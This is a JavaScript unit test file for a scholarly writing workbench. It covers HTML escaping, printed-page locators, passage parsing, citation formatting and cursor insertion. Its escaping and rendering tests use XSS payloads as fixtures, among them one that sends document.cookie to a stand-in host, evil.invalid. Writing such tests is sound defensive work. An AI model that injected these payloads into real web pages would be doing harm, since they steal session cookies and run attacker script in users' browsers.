/**
 * Executable zero-dependency ES2022 unit tests for XSS-safe HTML escaping
 * and Split-Screen Writing Workbench pure helpers (printed-page markers,
 * quotation + locator formatting, caret insertion, passage HTML rendering,
 * and accuracy sweep preview summaries).
 */

import test from "node:test";
import assert from "node:assert/strict";

import { escapeHtml } from "../../gloss/static/js/state.js";
import {
  formatPageLocator,
  extractPrintedPageLocator,
  parseReadingPassages,
  findSelectionLocator,
  formatQuotedCitationInsertion,
  insertTextAtCursor,
  renderReadingPassagesHtml,
  formatAccuracyPreviewSummary,
} from "../../gloss/static/js/workbench_helpers.js";

test("escapeHtml neutralizes XSS vectors, attribute breakouts, ampersands, nullish values, and preserves Unicode", () => {
  assert.equal(
    escapeHtml('<script>alert("xss")</script>'),
    "&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt;"
  );
  assert.equal(
    escapeHtml(`<img src=x onerror="fetch('//evil.invalid/?c='+document.cookie)">`),
    "&lt;img src=x onerror=&quot;fetch(&#39;//evil.invalid/?c=&#39;+document.cookie)&quot;&gt;"
  );
  assert.equal(
    escapeHtml(`" autofocus onfocus="alert(1)" data-k='v' & <svg/onload=1>`),
    "&quot; autofocus onfocus=&quot;alert(1)&quot; data-k=&#39;v&#39; &amp; &lt;svg/onload=1&gt;"
  );
  assert.equal(
    escapeHtml("Earman & Norton &amp; <M, g>"),
    "Earman &amp; Norton &amp;amp; &lt;M, g&gt;"
  );

  // Nullish and primitive coercion
  assert.equal(escapeHtml(null), "");
  assert.equal(escapeHtml(undefined), "");
  assert.equal(escapeHtml(""), "");
  assert.equal(escapeHtml(0), "0");
  assert.equal(escapeHtml(false), "false");
  assert.equal(escapeHtml(518), "518");

  // Scholarly Unicode characters survive untouched alongside escaped angle brackets
  const unicodeSample = "G\u00f6del\u2019s \u03bbx. \u25a1(\u03c6 \u2192 \u03c8) \u2014 \u00a72.1 <M, g>";
  assert.equal(
    escapeHtml(unicodeSample),
    "G\u00f6del\u2019s \u03bbx. \u25a1(\u03c6 \u2192 \u03c8) \u2014 \u00a72.1 &lt;M, g&gt;"
  );
});

test("formatPageLocator and extractPrintedPageLocator normalize printed-page markers and fallbacks", () => {
  assert.equal(formatPageLocator(""), "");
  assert.equal(formatPageLocator(null), "");
  assert.equal(formatPageLocator("518"), "p. 518");
  assert.equal(formatPageLocator("518-524"), "pp. 518-524");
  assert.equal(formatPageLocator("518\u2013524"), "pp. 518-524");
  assert.equal(formatPageLocator("518 \u2014 524"), "pp. 518-524");
  assert.equal(formatPageLocator("518-518"), "p. 518");
  assert.equal(formatPageLocator("page 12"), "p. 12");
  assert.equal(formatPageLocator("pages 12-14"), "pp. 12-14");
  assert.equal(formatPageLocator("pages 12-12"), "p. 12");
  assert.equal(formatPageLocator("p. 86"), "p. 86");
  assert.equal(formatPageLocator("pp. 86"), "p. 86");
  assert.equal(formatPageLocator("pp. 86\u201390"), "pp. 86-90");
  assert.equal(formatPageLocator("printed 518"), "p. 518");
  assert.equal(formatPageLocator("printed pp. 518-520"), "pp. 518-520");
  assert.equal(formatPageLocator("printed XII"), "p. xii");
  assert.equal(formatPageLocator("p. xii"), "p. xii");
  assert.equal(formatPageLocator("pp. xii-xiv"), "pp. xii-xiv");
  assert.equal(formatPageLocator("printed pages xii-xiv"), "pp. xii-xiv");
  assert.equal(formatPageLocator("printed pp. xii-xiv"), "pp. xii-xiv");
  assert.equal(formatPageLocator("xii", { allowBareRoman: true }), "p. xii");
  assert.equal(formatPageLocator("xii"), "xii");
  assert.equal(formatPageLocator("pi"), "pi");
  assert.equal(formatPageLocator("pm"), "pm");
  assert.equal(formatPageLocator("sec. 2.1"), "sec. 2.1");

  // Banner markers prefer printed page over PDF scan page, falling back to PDF page if unprinted
  assert.equal(
    extractPrintedPageLocator("--- page 14 (printed 518) ---\nEarman writes..."),
    "p. 518"
  );
  assert.equal(
    extractPrintedPageLocator("---- page 20 (printed pages 310-312) ----\nEarman writes..."),
    "pp. 310-312"
  );
  assert.equal(
    extractPrintedPageLocator("--- page 14 (printed pp. 518-519) ---\nEarman writes..."),
    "pp. 518-519"
  );
  assert.equal(
    extractPrintedPageLocator("--- page 3 (printed pp. xii-xiv) ---\nPreface..."),
    "pp. xii-xiv"
  );
  assert.equal(
    extractPrintedPageLocator("--- page 3 (printed xii) ---\nPreface..."),
    "p. xii"
  );
  assert.equal(
    extractPrintedPageLocator("--- page 14 ---\nUnnumbered scan..."),
    "p. 14"
  );

  // Bracketed and inline printed-page markers plus fallback reading locator
  assert.equal(
    extractPrintedPageLocator("[p. 175] Substantivalism fails."),
    "p. 175"
  );
  assert.equal(
    extractPrintedPageLocator("[pp. 88\u201390] Metric essentialism."),
    "pp. 88-90"
  );
  assert.equal(
    extractPrintedPageLocator("[printed p. xiv] Preface remarks."),
    "p. xiv"
  );
  assert.equal(
    extractPrintedPageLocator("[printed pp. xii-xiv] Preface range."),
    "pp. xii-xiv"
  );
  assert.equal(extractPrintedPageLocator("[pi] Constant in geometry."), "");
  assert.equal(
    extractPrintedPageLocator("Excerpt from printed pages 42-43 on manifold M."),
    "pp. 42-43"
  );
  assert.equal(
    extractPrintedPageLocator("Plain passage without inline marker.", "515-525"),
    "pp. 515-525"
  );
  assert.equal(extractPrintedPageLocator("Plain passage without marker."), "");
});

test("parseReadingPassages and findSelectionLocator segment page-marked extracts accurately", () => {
  assert.deepEqual(parseReadingPassages("   "), []);

  const extract = [
    "--- page 12 (printed 518) ---",
    "Diffeomorphic models represent",
    "the same physical situation.",
    "",
    "Leibniz Equivalence rejects bare haecceities.",
    "",
    "--- page 13 (printed 519) ---",
    "Determinism should fail only for empirical physics.",
  ].join("\n");

  const blocks = parseReadingPassages({ content_text: extract, locator: "518-519" });
  assert.equal(blocks.length, 3);
  assert.deepEqual(blocks[0], {
    index: 0,
    pdfPage: "12",
    printedPage: "518",
    locator: "p. 518",
    rawMarker: "--- page 12 (printed 518) ---",
    text: "Diffeomorphic models represent the same physical situation.",
  });
  assert.equal(blocks[1].locator, "p. 518");
  assert.equal(blocks[1].text, "Leibniz Equivalence rejects bare haecceities.");
  assert.equal(blocks[2].pdfPage, "13");
  assert.equal(blocks[2].printedPage, "519");
  assert.equal(blocks[2].locator, "p. 519");

  assert.equal(
    findSelectionLocator("Determinism should fail\nonly for empirical", blocks, "p. 1"),
    "p. 519"
  );
  assert.equal(
    findSelectionLocator("Unmatched selection phrase", blocks, "86"),
    "p. 86"
  );

  // Bracketed passages and numbered search hits
  const mixedHits = [
    "[p. 86] Manifold points lack intrinsic identity.",
    "[pp. 88-90]",
    "Metric relations are essential to spacetime points.",
    "1. Earman 1989 (printed p. 175): Hole diffeomorphisms preserve dynamical equations.",
  ].join("\n");
  const hitBlocks = parseReadingPassages(mixedHits);
  assert.deepEqual(
    hitBlocks.map((b) => ({ locator: b.locator, text: b.text })),
    [
      { locator: "p. 86", text: "Manifold points lack intrinsic identity." },
      { locator: "pp. 88-90", text: "Metric relations are essential to spacetime points." },
      { locator: "p. 175", text: "Hole diffeomorphisms preserve dynamical equations." },
    ]
  );

  // Page banners with "(printed pages 310-312)" and "(printed pp. xii-xiv)" plus non-page "[pi]"
  const multiWordBanners = [
    "--- page 3 (printed pp. xii-xiv) ---",
    "Preface remarks on manifold structure.",
    "",
    "---- page 20 (printed pages 310-312) ----",
    "[pi] denotes a constant rather than a roman page marker.",
  ].join("\n");
  const bannerBlocks = parseReadingPassages(multiWordBanners);
  assert.deepEqual(bannerBlocks, [
    {
      index: 0,
      pdfPage: "3",
      printedPage: "xii-xiv",
      locator: "pp. xii-xiv",
      rawMarker: "--- page 3 (printed pp. xii-xiv) ---",
      text: "Preface remarks on manifold structure.",
    },
    {
      index: 1,
      pdfPage: "20",
      printedPage: "310-312",
      locator: "pp. 310-312",
      rawMarker: "---- page 20 (printed pages 310-312) ----",
      text: "[pi] denotes a constant rather than a roman page marker.",
    },
  ]);
});

test("formatQuotedCitationInsertion formats verbatim quotes with scholarly source and printed-page locators", () => {
  assert.equal(formatQuotedCitationInsertion("   "), "");
  assert.equal(formatQuotedCitationInsertion('""'), "");
  assert.equal(formatQuotedCitationInsertion("\u201c   \u201d"), "");

  assert.equal(
    formatQuotedCitationInsertion(
      "  Diffeomorphic   models\nrepresent the same physical situation. ",
      { docTitle: "Earman 1989", locator: "printed 175" }
    ),
    '"Diffeomorphic models represent the same physical situation" (Earman 1989, p. 175).'
  );

  // Strips one pair of outer straight or curly quotes while preserving inner quotes
  assert.equal(
    formatQuotedCitationInsertion(
      '\u201cEarman rejects "hole" indeterminism.\u201d',
      { source: "Maudlin 1988", locator: "86-87" }
    ),
    '"Earman rejects "hole" indeterminism" (Maudlin 1988, pp. 86-87).'
  );

  // String locator shorthand, source-only, scholarly abbreviations, and bare quote
  assert.equal(
    formatQuotedCitationInsertion("Metric relations are essential.", "86"),
    '"Metric relations are essential" (p. 86).'
  );
  assert.equal(
    formatQuotedCitationInsertion("Metric relations are essential.", { docId: "maudlin-1988" }),
    '"Metric relations are essential" (maudlin-1988).'
  );
  assert.equal(
    formatQuotedCitationInsertion("Points, regions, etc.", { source: "Maudlin 1988", locator: "86" }),
    '"Points, regions, etc." (Maudlin 1988, p. 86)'
  );
  assert.equal(
    formatQuotedCitationInsertion("Metric relations are essential."),
    '"Metric relations are essential."'
  );
});

test("insertTextAtCursor handles start, middle, end, selection replacement, and context-aware spacing", () => {
  const quote = '"Metric relations are essential" (Maudlin 1988, p. 86).';

  // Empty draft
  const intoEmpty = insertTextAtCursor("", quote, 0, 0);
  assert.deepEqual(intoEmpty, {
    text: quote,
    cursor: quote.length,
    selectionStart: quote.length,
    selectionEnd: quote.length,
  });

  // Start of non-empty draft adds trailing space before existing word
  const atStart = insertTextAtCursor("Substantivalism fails.", '"Quote" (p. 1).', 0, 0);
  assert.equal(atStart.text, '"Quote" (p. 1). Substantivalism fails.');
  assert.equal(atStart.cursor, 15);

  // Middle of draft (before space vs after space) avoids double spaces
  const base = "Earman argues that determinism fails.";
  const midBeforeSpace = insertTextAtCursor(base, '"models agree" (p. 175)', 18, 18);
  assert.equal(
    midBeforeSpace.text,
    'Earman argues that "models agree" (p. 175) determinism fails.'
  );
  assert.equal(midBeforeSpace.cursor, 42);

  const midAfterSpace = insertTextAtCursor(base, '"models agree" (p. 175)', 19, 19);
  assert.equal(
    midAfterSpace.text,
    'Earman argues that "models agree" (p. 175) determinism fails.'
  );
  assert.equal(midAfterSpace.cursor, 42);

  // Before terminal period and inside parentheses: no spurious space before '.' or inside '()'
  const beforePeriod = insertTextAtCursor("Earman writes.", '"models agree" (p. 175)', 13, 13);
  assert.equal(beforePeriod.text, 'Earman writes "models agree" (p. 175).');

  const insideParens = insertTextAtCursor("See ()", '"models agree" (p. 175)', 5, 5);
  assert.equal(insideParens.text, 'See ("models agree" (p. 175))');

  // Selection replacement and default append at end
  const replaced = insertTextAtCursor(
    "Earman placeholder.",
    '"models agree" (p. 175)',
    7,
    18
  );
  assert.equal(replaced.text, 'Earman "models agree" (p. 175).');

  const atEnd = insertTextAtCursor("Earman objects.", '"models agree" (p. 175)');
  assert.equal(atEnd.text, 'Earman objects. "models agree" (p. 175)');
  assert.equal(atEnd.cursor, atEnd.text.length);

  // Blank insertion leaves draft unchanged and clamps out-of-range offsets safely
  const noop = insertTextAtCursor("Draft.", "   ", -5, 999);
  assert.deepEqual(noop, {
    text: "Draft.",
    cursor: 0,
    selectionStart: 0,
    selectionEnd: 6,
  });
});

test("renderReadingPassagesHtml escapes all untrusted text/attributes and formatAccuracyPreviewSummary summarizes counts", () => {
  assert.match(renderReadingPassagesHtml(null), /No reading selected\./);
  assert.match(
    renderReadingPassagesHtml({ content_text: "   " }),
    /has no text yet/
  );

  // Dual Printed vs PDF page badge and active Part target title
  const cleanHtml = renderReadingPassagesHtml(
    {
      content_text:
        "--- page 12 (printed 518) ---\nDiffeomorphic models represent the same physical situation.",
      locator: "p. 518",
    },
    { activePartCode: "1.2.1" }
  );
  assert.ok(cleanHtml.includes("Printed p. 518 \u00b7 PDF p. 12"));
  assert.ok(cleanHtml.includes("Insert quotation (p. 518) into Part 1.2.1"));

  // Hostile XSS payloads across content_text, locator, and activePartCode
  const hostileHtml = renderReadingPassagesHtml(
    {
      content_text:
        '--- page 2 (printed 10) ---\n<script>alert(1)</script><img src=x onerror="evil()">',
      locator: '" onclick="evil()" <svg/onload=1>',
    },
    { activePartCode: '1.1.1" autofocus onfocus="evil()' }
  );
  assert.equal(hostileHtml.includes("<script"), false);
  assert.equal(hostileHtml.includes("<img"), false);
  assert.equal(hostileHtml.includes("<svg"), false);
  assert.ok(hostileHtml.includes("&lt;script&gt;alert(1)&lt;/script&gt;"));
  assert.ok(
    hostileHtml.includes(
      "into Part 1.1.1&quot; autofocus onfocus=&quot;evil()"
    )
  );

  // Hostile reading.locator fallback when content_text has NO page banner
  const hostileLocatorFallbackHtml = renderReadingPassagesHtml(
    {
      content_text: "Bannerless reading excerpt with plain prose.",
      locator: '" onclick="evil()" <svg/onload=1><script>alert(2)</script>',
    },
    { activePartCode: "2.1.1" }
  );
  assert.equal(hostileLocatorFallbackHtml.includes("<svg"), false);
  assert.equal(hostileLocatorFallbackHtml.includes("<script"), false);
  assert.equal(hostileLocatorFallbackHtml.includes('onclick="evil()"'), false);
  assert.ok(
    hostileLocatorFallbackHtml.includes(
      'data-passage-locator="&quot; onclick=&quot;evil()&quot; &lt;svg/onload=1&gt;&lt;script&gt;alert(2)&lt;/script&gt;"'
    )
  );
  assert.ok(
    hostileLocatorFallbackHtml.includes(
      '<span class="pinned-page-badge">&quot; onclick=&quot;evil()&quot; &lt;svg/onload=1&gt;&lt;script&gt;alert(2)&lt;/script&gt;</span>'
    )
  );

  // Accuracy sweep preview summary states
  assert.equal(formatAccuracyPreviewSummary(null).badgeLabel, "0 dirty");
  assert.equal(
    formatAccuracyPreviewSummary({ empty_count: 3, dirty_count: 0, cached_count: 0 })
      .summaryLine,
    "No drafted Parts to grade (3 empty)."
  );
  const upToDate = formatAccuracyPreviewSummary({
    dirty_count: 0,
    cached_count: 4,
    empty_count: 1,
    frontier: { configured: true },
  });
  assert.equal(upToDate.badgeLabel, "Up to date");
  assert.equal(upToDate.canGradeDirty, false);
  assert.equal(upToDate.canGradeForce, true);
  assert.equal(upToDate.frontierConfigured, true);

  const dirtySummary = formatAccuracyPreviewSummary({
    counts: {
      dirty: 3,
      cached: 2,
      empty: 1,
      modified_since_last_grade: 2,
      never_graded: 1,
    },
    frontier: { configured: true },
  });
  assert.equal(dirtySummary.badgeLabel, "3 dirty");
  assert.equal(dirtySummary.canGradeDirty, true);
  assert.equal(
    dirtySummary.summaryLine,
    "3 dirty (2 modified, 1 ungraded) \u00b7 2 cached \u00b7 1 empty"
  );
});
